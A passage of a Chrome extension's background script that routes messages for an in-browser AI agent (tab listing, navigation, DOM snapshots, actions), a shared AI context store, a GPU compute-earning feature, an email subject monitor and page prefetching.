          sendResponse(offRes || { ok: false, error: "Offscreen DeepAgent host unavailable" });
        } catch (err) {
          sendResponse({ ok: false, error: err && err.message ? err.message : String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_RECEIPT_SWARM": {
      (async () => {
        try {
          await higherInitStoragePromise;
          await sharedAIContextInitPromise;
          const offRes = await sendToOffscreenAI("receipt_swarm", {
            imageDataUrl: msg.imageDataUrl || "",
            userNote: msg.userNote || "",
            fileName: msg.fileName || "receipt",
            targetFile: msg.targetFile || "/receipt_analysis.md",
            modelKey: msg.modelKey || "phi-3.5-vision",
            hydrateState: {
              enabled: higherEnabled,
              userDisabled: higherUserDisabled,
              modelKey: higherActiveModelKey,
            },
          });
          sendResponse(offRes || { ok: false, error: "Offscreen DeepAgent host unavailable" });
        } catch (err) {
          sendResponse({ ok: false, error: err && err.message ? err.message : String(err) });
        }
      })();
      return true;
    }

    case "PB_HIGHER_AGENT": {
      (async () => {
        try {
          await higherInitStoragePromise;
          await sharedAIContextInitPromise;
          const busContext = formatSharedAIContext(sharedAIContextEntries, { maxChars: 1800 });
          const mergedSharedContext = [busContext, msg.sharedContext || ""].filter(Boolean).join("\n");
          const offRes = await sendToOffscreenAI("agent", {
            prompt: msg.prompt || "",
            modelKey: msg.modelKey || null,
            threadId: msg.threadId || "default-thread",
            systemPrompt: msg.systemPrompt,
            sharedContext: mergedSharedContext,
            realmSummary: typeof msg.realmSummary === "string"
              ? msg.realmSummary.slice(0, 1800)
              : (typeof realmSummary === "string" ? realmSummary.slice(0, 1800) : ""),
            realmIntelligence: Array.isArray(msg.realmIntelligence)
              ? msg.realmIntelligence
              : (Array.isArray(realmIntelligence) ? realmIntelligence.slice(0, 30) : []),
            hydrateState: {
              enabled: higherEnabled,
              userDisabled: higherUserDisabled,
              modelKey: higherActiveModelKey,
            },
          });
          if (!offRes) {
            sendResponse({ ok: false, error: "Offscreen DeepAgent host unavailable" });
            return;
          }
          sendResponse(offRes);
        } catch (err) {
          sendResponse({ ok: false, error: err && err.message ? err.message : String(err) });
        }
      })();
      return true;
    }

    // ========================================================================
    //  TIER 2 IN-BROWSER QWEN / NANO ACTION AGENT — TAB ORCHESTRATION ROUTES
    // ========================================================================
    case "PB_AGENT_LIST_TABS": {
      (async () => {
        try {
          const allTabs = await chrome.tabs.query({});
          const webTabs = allTabs
            .filter((t) => t && t.id && /^https?:\/\//i.test(t.url || ""))
            .sort((a, b) => (b.lastAccessed || 0) - (a.lastAccessed || 0))
            .map((t) => ({
              id: t.id,
              windowId: t.windowId,
              active: Boolean(t.active),
              title: t.title || t.url,
              url: t.url,
              lastAccessed: t.lastAccessed || 0,
            }));
          sendResponse({ ok: true, tabs: webTabs });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err), tabs: [] });
        }
      })();
      return true;
    }

    case "PB_AGENT_OPEN_OR_NAVIGATE": {
      (async () => {
        try {
          let rawUrl = String(msg.url || "").trim();
          if (!rawUrl) { sendResponse({ ok: false, error: "Missing target URL" }); return; }
          if (!/^https?:\/\//i.test(rawUrl)) {
            if (/^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/.test(rawUrl)) rawUrl = "https://" + rawUrl;
            else { sendResponse({ ok: false, error: "Blocked unsafe URL scheme — only http(s) allowed." }); return; }
          }
          const parsed = new URL(rawUrl);
          if (parsed.protocol !== "http:" && parsed.protocol !== "https:") {
            sendResponse({ ok: false, error: "Only http:// and https:// URLs are permitted." });
            return;
          }

          let tab = null;
          if (msg.tabId) {
            try {
              tab = await chrome.tabs.update(msg.tabId, { url: parsed.href, active: Boolean(msg.focus) });
            } catch (_) {
              tab = null;
            }
          }
          if (!tab) {
            tab = await chrome.tabs.create({ url: parsed.href, active: Boolean(msg.focus) });
          }

          // Wait up to 6.5s for tab load completion so DOM snapshot sees real page content
          await new Promise((resolve) => {
            let done = false;
            const finish = () => {
              if (done) return;
              done = true;
              chrome.tabs.onUpdated.removeListener(onUpd);
              resolve();
            };
            const onUpd = (tid, info) => {
              if (tid === tab.id && info.status === "complete") finish();
            };
            chrome.tabs.onUpdated.addListener(onUpd);
            setTimeout(finish, 6500);
          });

          const latest = await chrome.tabs.get(tab.id).catch(() => tab);
          sendResponse({ ok: true, tabId: latest.id, url: latest.url || parsed.href, title: latest.title || parsed.hostname });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_AGENT_SNAPSHOT_TAB": {
      (async () => {
        try {
          let targetTabId = msg.tabId || null;
          if (!targetTabId) {
            const tabs = await chrome.tabs.query({});
            const webTabs = tabs
              .filter((t) => t && t.id && /^https?:\/\//i.test(t.url || ""))
              .sort((a, b) => (b.lastAccessed || 0) - (a.lastAccessed || 0));
            targetTabId = webTabs[0]?.id || null;
          }
          if (!targetTabId) {
            sendResponse({ ok: false, error: "No open web tab found. Include a website URL (e.g. /act open wikipedia.org and search ...) to launch one!" });
            return;
          }

          const sendSnap = () =>
            new Promise((resolve) => {
              chrome.tabs.sendMessage(targetTabId, { type: "PB_AGENT_DOM_SNAPSHOT", maxElements: msg.maxElements || 65 }, (res) => {
                if (chrome.runtime.lastError || !res?.ok) resolve(null);
                else resolve(res);
              });
            });

          let snap = await sendSnap();
          if (!snap && chrome.scripting?.executeScript) {
            try {
              await chrome.scripting.executeScript({ target: { tabId: targetTabId }, files: ["PBContent.js"] });
              await new Promise((r) => setTimeout(r, 250));
              snap = await sendSnap();
            } catch (_) {}
          }
          if (!snap) {
            sendResponse({ ok: false, error: "Could not inspect this tab (it may be a restricted chrome:// page or still loading)." });
            return;
          }
          sendResponse({ ok: true, tabId: targetTabId, snapshot: snap });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_AGENT_HIGHLIGHT": {
      (async () => {
        try {
          if (!msg.tabId) { sendResponse({ ok: false }); return; }
          const type = msg.clear ? "PB_AGENT_CLEAR_HIGHLIGHT" : "PB_AGENT_HIGHLIGHT_ELEMENT";
          chrome.tabs.sendMessage(msg.tabId, { type, targetId: msg.targetId, label: msg.label || "" }, (res) => {
            if (chrome.runtime.lastError) sendResponse({ ok: false });
            else sendResponse(res || { ok: true });
          });
        } catch (_) {
          sendResponse({ ok: false });
        }
      })();
      return true;
    }

    case "PB_AGENT_EXECUTE": {
      (async () => {
        try {
          if (!msg.tabId) { sendResponse({ ok: false, error: "Missing target tabId" }); return; }
          chrome.tabs.sendMessage(
            msg.tabId,
            {
              type: "PB_AGENT_EXEC_ACTION",
              action: msg.action,
              targetId: msg.targetId,
              value: msg.value,
              direction: msg.direction,
              pressEnter: Boolean(msg.pressEnter),
            },
            (res) => {
              if (chrome.runtime.lastError) {
                sendResponse({ ok: false, error: chrome.runtime.lastError.message });
              } else {
                sendResponse(res || { ok: false, error: "No response from page content script" });
              }
            }
          );
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_AGENT_PLAN_STEP": {
      (async () => {
        try {
          await higherInitStoragePromise;
          if (!higherEnabled || higherUserDisabled) {
            sendResponse({ ok: false, needsHigherAI: true, error: "Higher AI is currently off" });
            return;
          }
          const planPrompt = String(msg.prompt || "");
          const promptId = "agent-plan-" + Date.now();
          const offRes = await sendToOffscreenAI("ask", {
            prompt: planPrompt,
            modelKey: msg.modelKey || higherActiveModelKey || null,
            promptId,
            silentBroadcast: true,
            hydrateState: {
              enabled: higherEnabled,
              userDisabled: higherUserDisabled,
              modelKey: higherActiveModelKey,
            },
          });
          if (!offRes || !offRes.ok) {
            sendResponse({ ok: false, error: offRes?.error || "Higher AI planner unavailable" });
            return;
          }
          sendResponse({ ok: true, text: offRes.text || offRes.reply || "", modelLabel: offRes.modelLabel || higherActiveModelKey });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_SHARED_CONTEXT_APPEND": {
      (async () => {
        await sharedAIContextInitPromise;
        const entry = appendSharedAIContext({
          source: msg.source || "nano",
          modelLabel: msg.modelLabel || (msg.source === "nano" ? "Gemini Nano Prime" : "Higher AI"),
          userText: msg.userText || "",
          assistantText: msg.assistantText || "",
          meta: msg.meta || null,
        });
        sendResponse({ ok: true, entry, count: sharedAIContextEntries.length });
      })();
      return true;
    }

    case "PB_SHARED_CONTEXT_GET": {
      (async () => {
        await sharedAIContextInitPromise;
        const sinceTs = Number(msg.sinceTs) || 0;
        const excludeSource = msg.excludeSource || null;
        const maxChars = Number(msg.maxChars) || 1600;
        const formatted = formatSharedAIContext(sharedAIContextEntries, { sinceTs, excludeSource, maxChars });
        const latestTs = sharedAIContextEntries.length > 0
          ? sharedAIContextEntries[sharedAIContextEntries.length - 1].ts
          : 0;
        sendResponse({
          ok: true,
          entries: sharedAIContextEntries,
          formatted,
          latestTs,
          count: sharedAIContextEntries.length,
        });
      })();
      return true;
    }

    case "PB_SHARED_CONTEXT_CLEAR": {
      (async () => {
        await sharedAIContextInitPromise;
        sharedAIContextEntries = [];
        safeStorageSet({ [SHARED_AI_CONTEXT_STORAGE_KEY]: [] });
        sendResponse({ ok: true, count: 0 });
      })();
      return true;
    }

    case "PB_HIGHER_REGISTER_MODELS": {
      (async () => {
        const offRes = await sendToOffscreenAI("register_models", {
          models: Array.isArray(msg.models) ? msg.models : [],
        });
        sendResponse(offRes || { ok: false, error: "Offscreen AI host unavailable" });
      })();
      return true;
    }

    case "PB_HEROGPU_GET_CONFIG": {
      (async () => {
        try {
          await migrateHeroBudgetOnce();
          const saved = await chrome.storage.local.get(["pwHeroGpuOperatorKey", "pwHeroGpuEnabled", "pwHeroGpuMaxMemoryMb"]);
          sendResponse({
            ok: true,
            operatorKey: String(saved?.pwHeroGpuOperatorKey || "").trim(),
            enabled: saved?.pwHeroGpuEnabled === true,
            maxMemoryBudgetMb: Number(saved?.pwHeroGpuMaxMemoryMb) || 2512,
          });
        } catch (err) {
          sendResponse({ ok: false, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_HEROGPU_STATE_PUSH": {
      if (msg.state && typeof msg.state === "object") {
        const incoming = { ...msg.state };
        (async () => {
          try {
            const nowMs = Date.now();
            const store = await chrome.storage.local.get(["pwHeroGpuRunSince", "pwHeroGpuLastPushAt"]);
            if (incoming.status === "running") {
              // Keep ORIGINAL run start across offscreen restarts (gap < 5 min) so uptime reflects real continuous running time
              const gapOk = store?.pwHeroGpuLastPushAt && (nowMs - Number(store.pwHeroGpuLastPushAt)) < 5 * 60 * 1000;
              const since = gapOk && store?.pwHeroGpuRunSince ? Number(store.pwHeroGpuRunSince) : nowMs;
              incoming.startedAt = new Date(since).toISOString();
              await chrome.storage.local.set({ pwHeroGpuRunSince: since, pwHeroGpuLastPushAt: nowMs });
            } else if (incoming.status === "disabled" || incoming.status === "standby_no_key" || incoming.status === "error") {
              await chrome.storage.local.set({ pwHeroGpuRunSince: 0, pwHeroGpuLastPushAt: 0 });
            }
          } catch (_) {}
          lastHeroGpuState = { ...incoming };
          safeStorageSet({ pwHeroGpuLastState: lastHeroGpuState });
        })();
      }
      sendResponse({ ok: true });
      return true;
    }

    case "PB_HEROGPU_STATUS":
    case "PB_HEROGPU_TOGGLE":
    case "PB_HEROGPU_SET_KEY": {
      (async () => {
        try {
          await migrateHeroBudgetOnce();
          const op = msg.type === "PB_HEROGPU_STATUS"
            ? "status"
            : (msg.type === "PB_HEROGPU_TOGGLE" ? "toggle" : "set_key");

          const maskHeroKey = (k) => {
            const s = String(k || "").trim();
            if (!s || /REPLACE_WITH|YOUR_OPERATOR_KEY/i.test(s)) return "";
            return s.length <= 8 ? "****" : `${s.slice(0, 4)}...${s.slice(-4)}`;
          };
          const isValidHeroKey = (k) => {
            const s = String(k || "").trim();
            return Boolean(s && s.length >= 8 && !/REPLACE_WITH|YOUR_OPERATOR_KEY/i.test(s));
          };

          // Persist key / toggle state immediately in chrome.storage.local BEFORE messaging offscreen
          // so the key is NEVER lost even if the offscreen document is still waking up!
          if (op === "set_key") {
            const cleanKey = String(msg.operatorKey || "").trim();
            const maxMb = Number(msg.maxMemoryBudgetMb) || 2512;
            const enableNow = msg.enable !== false && isValidHeroKey(cleanKey);
            await chrome.storage.local.set({
              pwHeroGpuOperatorKey: cleanKey,
              pwHeroGpuMaxMemoryMb: maxMb,
              pwHeroGpuEnabled: enableNow,
            });
            lastHeroGpuState = {
              ...lastHeroGpuState,
              enabled: enableNow,
              hasOperatorKey: isValidHeroKey(cleanKey),
              keyPreview: maskHeroKey(cleanKey),
              maxMemoryBudgetMb: maxMb,
              status: enableNow ? "starting" : (isValidHeroKey(cleanKey) ? "disabled" : "standby_no_key"),
              updatedAt: new Date().toISOString(),
            };
          } else if (op === "toggle") {
            const wantOn = Boolean(msg.enabled);
            await chrome.storage.local.set({ pwHeroGpuEnabled: wantOn });
            lastHeroGpuState = {
              ...lastHeroGpuState,
              enabled: wantOn,
              status: wantOn ? "starting" : (lastHeroGpuState.hasOperatorKey ? "disabled" : "standby_no_key"),
              updatedAt: new Date().toISOString(),
            };
          } else {
            // Sync accurate status from chrome.storage.local even before offscreen replies
            // (hydrates pwHeroGpuLastState + pwHeroGpuRunSince so MV3 SW sleep never flips "running" back to "starting")
            const saved = await chrome.storage.local.get([
              "pwHeroGpuOperatorKey",
              "pwHeroGpuEnabled",
              "pwHeroGpuMaxMemoryMb",
              "pwHeroGpuLastState",
              "pwHeroGpuRunSince",
            ]);
            const savedKey = String(saved?.pwHeroGpuOperatorKey || "").trim();
            const hasKey = isValidHeroKey(savedKey);
            const isEnabled = saved?.pwHeroGpuEnabled === true;
            const prevStatus = lastHeroGpuState.status === "running"
              ? "running"
              : (saved?.pwHeroGpuLastState?.status === "running" ? "running" : lastHeroGpuState.status);
            const runSinceIso = saved?.pwHeroGpuRunSince
              ? new Date(Number(saved.pwHeroGpuRunSince)).toISOString()
              : (lastHeroGpuState.startedAt || saved?.pwHeroGpuLastState?.startedAt || null);
            lastHeroGpuState = {
              ...lastHeroGpuState,
              enabled: isEnabled,
              hasOperatorKey: hasKey,
              keyPreview: maskHeroKey(savedKey),
              maxMemoryBudgetMb: Number(saved?.pwHeroGpuMaxMemoryMb) || lastHeroGpuState.maxMemoryBudgetMb || 2512,
              startedAt: prevStatus === "running" ? runSinceIso : lastHeroGpuState.startedAt,
              status: hasKey
                ? (prevStatus === "running" ? "running" : (isEnabled ? "starting" : "disabled"))
                : "standby_no_key",
            };
          }

          // Wake the single MV3 Offscreen Document (real function name: ensureHigherOffscreen!)
          if (typeof ensureHigherOffscreen === "function") {
            const hadDoc = typeof hasLiveHigherOffscreen === "function" ? await hasLiveHigherOffscreen() : false;
            await ensureHigherOffscreen();
            if (!hadDoc) {
              await new Promise((r) => setTimeout(r, 350));
            }
          }

          const savedNow = await chrome.storage.local.get(["pwHeroGpuOperatorKey", "pwHeroGpuEnabled", "pwHeroGpuMaxMemoryMb"]);
          const resolvedOpKey =
            op === "set_key"
              ? String(msg.operatorKey || "").trim()
              : String(savedNow?.pwHeroGpuOperatorKey || "").trim();
          const resolvedEnabled =
            op === "toggle"
              ? Boolean(msg.enabled)
              : (op === "set_key" ? (msg.enable !== false && isValidHeroKey(resolvedOpKey)) : savedNow?.pwHeroGpuEnabled === true);
          const resolvedMaxMb = Number(msg.maxMemoryBudgetMb || savedNow?.pwHeroGpuMaxMemoryMb) || 2512;

          const sendToHeroOffscreen = () =>
            new Promise((resolve) => {
              chrome.runtime.sendMessage(
                {
                  target: "pb-offscreen-herogpu",
                  op,
                  enabled: resolvedEnabled,
                  operatorKey: resolvedOpKey,
                  maxMemoryBudgetMb: resolvedMaxMb,
                  enable: msg.enable,
                },
                (res) => {
                  if (chrome.runtime.lastError || !res) {
                    resolve(null);
                    return;
                  }
                  resolve(res);
                }
              );
            });

          let offRes = await sendToHeroOffscreen();
          if (!offRes) {
            await new Promise((r) => setTimeout(r, 450));
            offRes = await sendToHeroOffscreen();
          }
          if (offRes) {
            if (offRes.state) {
              if (offRes.state.status === "running") {
                const rs = await chrome.storage.local.get(["pwHeroGpuRunSince"]).catch(() => ({}));
                if (rs?.pwHeroGpuRunSince) {
                  offRes.state.startedAt = new Date(Number(rs.pwHeroGpuRunSince)).toISOString();
                }
              }
              lastHeroGpuState = { ...lastHeroGpuState, ...offRes.state };
              safeStorageSet({ pwHeroGpuLastState: lastHeroGpuState });
            }
            sendResponse(offRes);
            return;
          }
          sendResponse({
            ok: op === "set_key" || op === "status",
            state: lastHeroGpuState,
            note: "Key saved to extension storage; HeroGPU offscreen initializing.",
          });
        } catch (err) {
          sendResponse({ ok: false, state: lastHeroGpuState, error: err?.message || String(err) });
        }
      })();
      return true;
    }

    case "PB_EMAIL_MONITOR_CHECK_NOW": {
      (async () => {
        const result = await runBackgroundEmailSubjectMonitor({ manual: true, userID: msg.userID, alias: msg.alias });
        sendResponse(result);
      })();
      return true;
    }

    case "PB_EMAIL_MONITOR_TOGGLE": {
      (async () => {
        const enabled = msg.enabled !== false;
        await safeStorageSet({ pwEmailMonitorEnabled: enabled });
        setupEmailMonitorAlarm(enabled);
        sendResponse({ ok: true, enabled });
      })();
      return true;
    }

    case "PB_SWARM_TASKS": {
      (async () => {
        const offRes = await sendToOffscreenAI("swarm_tasks", {
          action: msg.action || "list",
        });
        sendResponse(offRes || { ok: false, error: "Offscreen AI host unavailable" });
      })();
      return true;
    }

    case "PB_SWARM_FILES": {
      (async () => {
        const offRes = await sendToOffscreenAI("swarm_files", {
          action: msg.action || "list",
          path: msg.path || null,
        });
        sendResponse(offRes || { ok: false, error: "Offscreen AI host unavailable" });
      })();
      return true;
    }

    case "PB_SWARM_REPORTS": {
      (async () => {
        const offRes = await sendToOffscreenAI("swarm_reports", {
          action: msg.action || "list",
        });
        sendResponse(offRes || { ok: false, error: "Offscreen AI host unavailable" });
      })();
      return true;
    }

    case "PB_COMPANION_RESUME":
      ServiceWorkerOnline = true;
      safeStorageSet({ ServiceWorkerOnline });
      sendResponse({ ok: true, ServiceWorkerOnline });
      break;

    case "OPEN_TAB_BACK":
      sendResponse({ ok: true, comeback, comebackURL });
      comeback = false;
      comebackURL = null;
      break;
    
    case "PB_COMPANION_CHECK":
      if (msg.pulseTabs) pulseTabs = msg.pulseTabs;
      if (msg.CompanionDeprivation) {
        if (!WasmSuccess) {
          if (!CompanionDeprivation) {
            CompanionMessage = "Always Learning and Thriving..";
          } else if (CompanionMessage === "<-- Infusing Earning Adrenaline ⚡ -->") {
            CompanionMessage = "Earning Adrenaline ⚡ Infused & Ready..";
          } else if (CompanionMessage === "Earning Adrenaline ⚡ Infused & Ready..") {
            CompanionMessage = "Starting up PulseEarner GPU Engine...";
          } else if (CompanionMessage.includes(timeProof)) {
          } else if (CompanionMessage === "Starting up PulseEarner GPU Engine...") {
            CompanionMessage = "<-- Running a PulseEarner Earner Test Job -->";
            (async () => {
              try {
                await runEngineTest();
                PB_LOG2.event("System Companion: Pulse Earner Wasm Engine Initiating for Backup..", pulseWasmCompute);
              } catch (err) {
                CompanionMessage = `[<font color="red">FAILURE</font>] Pulse Earner TEST Failed.. ` + timeProof;
                PB_LOG2.event("System Companion: Pulse Earner Wasm Engine had an Error!", pulseWasmCompute);
              }
            })();
          } else {
            CompanionMessage = "<-- Infusing Earning Adrenaline ⚡ -->";
          }
          CompanionDeprivation = msg.CompanionDeprivation;
        } else {
          if (runWasmTest) {
            CompanionMessage = "<-- Running User-Called Earner Test Job -->";
            runWasmTest = false;
          } else if (CompanionMessage === "Earning Adrenaline ⚡ Infused & Ready..") {
            CompanionMessage = "Starting up PulseEarner GPU Engine...";
          } else if (CompanionMessage === "Starting up PulseEarner GPU Engine...") {
            CompanionMessage = "<-- Running a PulseEarner Earner Test Job -->";
          } else if (CompanionMessage === "<-- Running a PulseEarner Earner Test Job -->") {
            CompanionMessage = `[<font color="lightgreen">Success</font>] Received Earner TEST Proof.. ` + timeProof;
          } else if (typeof CompanionMessage === "string" && CompanionMessage.includes("Received Earner TEST Proof")) {
            CompanionMessage = `<-- 4 PulseEarners have Risen to the Task -->`;
          } else if (typeof CompanionMessage === "string" && CompanionMessage.includes("4 PulseEarners have Risen")) {
            CompanionMessage = "Waiting for PulseEarners to Send Test Batches...";
          } else if (typeof CompanionMessage === "string" && timeProof && CompanionMessage.includes(timeProof) && !CompanionMessage.includes("Received Earner TEST Proof")) {
          }
        }
      }
       chrome.storage.local.get(["ServiceWorkerOnline"], (res) => {
        if (res.ServiceWorkerOnline !== undefined) {
          ServiceWorkerOnline = res.ServiceWorkerOnline;
        }
        // Send the response INSIDE the callback!
        sendResponse({ ok: true, ServiceWorkerOnline, CompanionMessage, realmSummary, realmIntelligence });
      });

      return true; // Now this is valid because sendResponse is called asynchronously above!
    
    case "PBEXTSETTINGS_GET":
      pbLoadExtensionSettings().then((settings) => {
        sendResponse({ ok: true, settings });
      });
      return true;
    
    case "PBCONTENT_REALM_CLAIM":
      if (msg.realm) {
        const realm = msg.realm;
        let pwoffline = makeOfflineKey(realm);
        comebackURL = pwoffline;
        pbPrefetch([pwoffline]);
        PB_LOG2.save("PBCONTENT_REALM_CLAIM", pwoffline);
        sendResponse({ ok: true, realm: pwoffline });
      }
      break;

    case "PBAUTHORITY_REALM": {
      const srcOrigin = String(msg.sourceOrigin || "").toLowerCase();
      const isEarnerNoise = Boolean(msg.isBackgroundIframe) || /(?:neurolov\.tech|mellowtel\.com|olostep\.com|mellow\.tel)/i.test(srcOrigin);
      if (msg.realm && !isEarnerNoise) {
        authorityRealm = msg.realm;
      }
      if (msg.realmSummary && !isEarnerNoise) {
        realmSummary = msg.realmSummary;
      }
      if (msg.realmIntelligence && !isEarnerNoise) {
        const cleanLinks = Array.isArray(msg.realmIntelligence)
          ? msg.realmIntelligence.filter((l) => l && !/(?:neurolov\.tech|mellowtel\.com|olostep\.com|mellow\.tel)/i.test(String(l.href || "")))
          : [];
        if (cleanLinks.length > 0) {
          realmIntelligence = cleanLinks;
        }
      }
      if (Array.isArray(msg.webmailSubjects) && msg.webmailSubjects.length > 0) {
        globalThis.__PB_WEBMAIL_SUBJECTS__ = msg.webmailSubjects.slice(0, 20);
        try {
          chrome.storage.local.set({ pbWebmailSubjects: globalThis.__PB_WEBMAIL_SUBJECTS__ });
        } catch (_) {}
      }
      if (msg.assumedValue) {
        HisassumedValue = msg.assumedValue;
        // Clean the incoming value (handles both formatted strings and existing numbers)
        const cleanValue = typeof HisassumedValue === 'string' 
          ? parseFloat(HisassumedValue.replace(/[^0-9.-]+/g, '')) 
          : Number(HisassumedValue);
        HisassumedValue = cleanValue;
      }
      if (msg.lastEarnBatch) {
        lastEarnBatch = msg.lastEarnBatch;
      }
      if (msg.MyPulseIdentity) {
        MyPulseIdentity = msg.MyPulseIdentity;
        if (msg.MyPulseBusiness) {
          MyPulseBusiness = msg.MyPulseBusiness;
        }
      }
      if (msg.MyPulseBusiness) {
        MyPulseBusiness = msg.MyPulseBusiness;
      }
      sendResponse({ ok: true });
      break;
    }

    case "PB_WEBMAIL_SUBJECTS_GET": {
      const cached = Array.isArray(globalThis.__PB_WEBMAIL_SUBJECTS__) ? globalThis.__PB_WEBMAIL_SUBJECTS__ : [];
      if (cached.length > 0) {
        sendResponse({
          ok: true,
          subjects: cached,
          importantCount: cached.filter((s) => s && s.important).length,
        });
        break;
      }
      chrome.storage.local.get(["pbWebmailSubjects"], (d) => {
        const list = Array.isArray(d?.pbWebmailSubjects) ? d.pbWebmailSubjects : [];
        sendResponse({
          ok: true,
          subjects: list,
          importantCount: list.filter((s) => s && s.important).length,
        });
      });
      return true;
    }

    case "PBEARNER_HIDDEN":
      if (msg.EarnHidden) {
        EarnHidden = msg.EarnHidden;
        console.log(EarnHidden);
        sendResponse({ ok: true, EarnHidden });
      }
      break;
    
    case "PULSE_TETHER_ACTIVATE":
      if (msg.tetherCode) {
        TetherCode = msg.tetherCode;
        console.log("Tether Code Found from PulseWorld Extension Page: " + TetherCode);
      }
      sendResponse({ ok: true, TetherCode });
      break;

    case "PB_REALM_INTEL_GET":
      sendResponse({
        ok: true,
        realmSummary: typeof realmSummary === "string" ? realmSummary.slice(0, 2500) : "",
        realmIntelligence: Array.isArray(realmIntelligence) ? realmIntelligence.slice(0, 50) : [],
      });
      break;

    case "PBAUTHORITY_REALM_CLAIM":
      sendResponse({ ok: true, realm: authorityRealm, pulseTabs, realmSummary, realmIntelligence });
      authorityRealm = null;
      break;

    case "PBSETTINGS_GET":
      pbLoadSettings().then((settings) => {
        PulseRealmState.settings = settings || {};
        PulseRealmSettings = settings || {};
        sendResponse({ ok: true, settings });
      });
      return true;

    case "PBSETTINGS_SET":
      pbSaveSettings(msg.settings || {}).then(() => {
        PB_LOG2.info("PBSETTINGS_SET", msg.settings);
        sendResponse({ ok: true });
      });
      return true;

    case "PBCONSOLE_SET":
      pbSaveConsole(msg.console || {}).then(() => {
        PB_LOG2.info("PBCONSOLE_SET", msg.console);
        sendResponse({ ok: true });
      });
      return true;

    case "PBSETTINGS_RESET":
      pbSaveSettings(PB_SW_SETTINGS).then(() => {
        PB_LOG2.info("PBSETTINGS_RESET", "Defaults Restored");
        sendResponse({ ok: true });
      });
      return true;

    // -------------------------------------------------------
    // NAVIGATION EVENT → automatic acceleration
    // -------------------------------------------------------
    case "PBNAV_EVENT":
      if (msg.url) {
        const realm = msg.url;
        pbPrefetch([realm]);
        pbAccelerate(realm);
        if (realm.includes("PulseWorldAuthority")) {
          PulseRealmState.lastDomainClass = "Not Exactly Sure...";
        } else {
          PulseRealmState.lastDomainClass = msg.domainClass;
        }
        PulseRealmState.bands = msg.bands;
        let origin = new URL(realm).origin
        PulseRealmState.lastWarmOrigin = origin;
        PulseRealmState.lastURL = realm;
        PulseRealmState.warmPathsTriggered += 1;
        PulseRealmState.navHistory.push(realm);
        PulseRealmState.navEvents.push(msg);
        PB_LOG2.event("PBNAV_EVENT", realm);
      }
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // Manual hooks (DevOverlay / popup)
    // -------------------------------------------------------
    case "PBACC_PREFETCH":
      if (Array.isArray(msg.urls)) pbPrefetch(msg.urls);
      sendResponse({ ok: true });
      break;

    case "PBACC_PRECONNECT":
      if (Array.isArray(msg.origins)) pbPreconnect(msg.origins);
      sendResponse({ ok: true });
      break;

    case "PBACC_PRELOAD":
      if (msg.origin) pbPreload(msg.origin);
      PB_LOG2.info("PBACC_PRELOAD", msg.origin);
      sendResponse({ ok: true });
      break;

    case "PBACC_GPUWARM":
      PulseRealmState.gpuEnabled = msg.gpuEnabled;
      sendResponse({ ok: true });
      break;

    case "PBACC_GPUWARM_EXTRA":
      PulseRealmState.gpuEnabled = msg.gpuEnabled;
      sendResponse({ ok: true });
      break;

    case "PBACC_DECODEWARM":
      PulseRealmState.imagesDecoded += msg.count || 1;
      sendResponse({ ok: true });
      break;

    case "PBACC_DECODEWARM_EXTRA":
      PulseRealmState.imagesDecoded += msg.count || 1;
      sendResponse({ ok: true });
      break;
      

    // -------------------------------------------------------
    // REALM + WARM-PATH PHYSICS
    // -------------------------------------------------------
    case "PBACC_REALMWARM":
      if (msg.origin) {
        pbRealmWarm(msg.origin);
        PulseRealmState.warmPathsTriggered += 1;
        PulseRealmState.lastWarmOrigin = msg.origin;
        PB_LOG2.info("PBACC_REALMWARM", msg.origin);
      }
      sendResponse({ ok: true });
      break;

    case "PBACC_WARMPATH_EVENT":
      if (Array.isArray(msg.origins)) {
        pbWarmPaths(msg.origins);
        // 🔥 Realm + HUD integration
        PulseRealmState.warmPathsTriggered += msg.origins.length || 1;
        PB_LOG2.info("PBACC_WARMPATH_EVENT", msg.origins);
      }
      sendResponse({ ok: true });
      break;
    
    case "PBWARM_NOVA_EVENT":
      if (Array.isArray(msg.origins)) {
        pbWarmPaths(msg.origins);
        temporaryLinks = msg.origins;
        // 🔥 Realm + HUD integration
        PulseRealmState.warmPathsTriggered += msg.origins.length || 1;
        PB_LOG2.info("PBACC_WARMPATH_EVENT", msg.origins);
      }
      sendResponse({ ok: true });
      break;

    case "FIRSTPRE_WARMPATH_EVENT":
      // 🔥 Realm + HUD integration
      PulseRealmState.warmPathsTriggered += msg.origins.length || 1;
      sendResponse({ ok: true });
      break;

    case "FIRSTPOST_WARMPATH_EVENT":
      if (Array.isArray(msg.origins)) {
        pbWarmPaths(msg.origins);
        PB_LOG2.info("FIRSTPOST_WARMPATH_EVENT", msg.origins);
      }
      sendResponse({ ok: true });
      break;

    case "PBACC_WARMPATH_EXTERNAL":
      PulseRealmState.warmPathsTriggered += msg.count || 1;
      sendResponse({ ok: true });
      break;

    case "PBCHECK_MEMORY":
      if (msg.override) HelperHudBoolean = true;
      if (msg.MyLocalMemoryLayer && msg.MyLocalMemoryLayer.usedHeapMB) {
        LocalMemoryLayer = msg.MyLocalMemoryLayer;
        const usedHeap = msg.MyLocalMemoryLayer.usedHeapMB;
        LocalMemoryLayerMB = Number(usedHeap.replace(" MB", "").trim());
        LocalMemoryLayerMB = LocalMemoryLayerMB.toFixed(2);
        if (WeLocalMemoryLayerMB) {
          LocalMemoryLayerMB = Number(LocalMemoryLayerMB) + Number(WeLocalMemoryLayerMB);
          LocalMemoryLayerMB = LocalMemoryLayerMB.toFixed(2);
          sendResponse({ ok: true, LocalMemoryLayerMB, WeLocalMemoryLayerMB, MoveableAIConsole });
        } else {
          WeLocalMemoryLayerMB = WeLocalMemoryLayerMBackup;
          sendResponse({ ok: true, LocalMemoryLayerMB, WeLocalMemoryLayerMBackup, MoveableAIConsole });
          WeLocalMemoryLayerMBackup = 0;
        }
      }
      if (msg.OurLocalMemoryLayer && msg.OurLocalMemoryLayer.usedHeapMB) {
